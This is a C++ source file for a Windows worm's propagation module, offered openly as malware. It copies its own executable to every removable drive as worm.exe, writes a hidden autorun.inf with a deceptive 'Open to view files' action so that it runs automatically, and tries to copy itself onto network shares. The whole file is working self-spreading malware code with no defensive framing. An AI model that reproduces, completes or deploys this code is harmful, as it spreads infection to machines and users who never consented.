#include "propagator.h"
#include <iostream>
#include <windows.h>
#include <fstream>
#include <string>
#include "logger.h"

void Propagator::propagate() {
    Logger logger;
    logger.log("Starting self-propagation...");
    
    char buffer[MAX_PATH];
    GetModuleFileNameA(NULL, buffer, MAX_PATH);
    std::string currentPath(buffer);
    logger.log("Current executable path: " + currentPath);

    // Get system drives
    char drives[256];
    GetLogicalDriveStringsA(256, drives);

    // Iterate through all drives
    for (char* drive = drives; *drive; drive += strlen(drive) + 1) {
        // Check if drive is removable (USB drives)
        UINT driveType = GetDriveTypeA(drive);
        if (driveType == DRIVE_REMOVABLE) {
            logger.log("Found removable drive: " + std::string(drive));
            
            std::string targetPath = std::string(drive) + "worm.exe";
            if (CopyFileA(currentPath.c_str(), targetPath.c_str(), FALSE)) {
                logger.log("Copied worm to: " + targetPath);

                // Create autorun.inf for USB drive
                std::string autorunPath = std::string(drive) + "autorun.inf";
                std::ofstream autorunFile(autorunPath);
                if (autorunFile.is_open()) {
                    autorunFile << "[autorun]\n";
                    autorunFile << "open=worm.exe\n";
                    autorunFile << "action=Open to view files\n";
                    autorunFile.close();
                    SetFileAttributesA(autorunPath.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
                    logger.log("Created autorun.inf at: " + autorunPath);
                }
            } else {
                logger.log("Failed to copy worm to: " + targetPath);
            }
        }
    }

    // Network propagation
    // Get network shares
    HANDLE hFind;
    WIN32_FIND_DATAA findFileData;
    hFind = FindFirstFileA("\\\\*\\*", &findFileData);
    if (hFind != INVALID_HANDLE_VALUE) {
        do {
            if (findFileData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                std::string shareName = findFileData.cFileName;
                if (shareName != "." && shareName != "..") {
                    std::string targetPath = "\\\\" + shareName + "\\worm.exe";
                    if (CopyFileA(currentPath.c_str(), targetPath.c_str(), FALSE)) {
                        logger.log("Copied worm to network share: " + targetPath);
                    } else {
                        logger.log("Failed to copy worm to network share: " + targetPath);
                    }
                }
            }
        } while (FindNextFileA(hFind, &findFileData) != 0);
        FindClose(hFind);
    }

    logger.log("Self-propagation completed");
}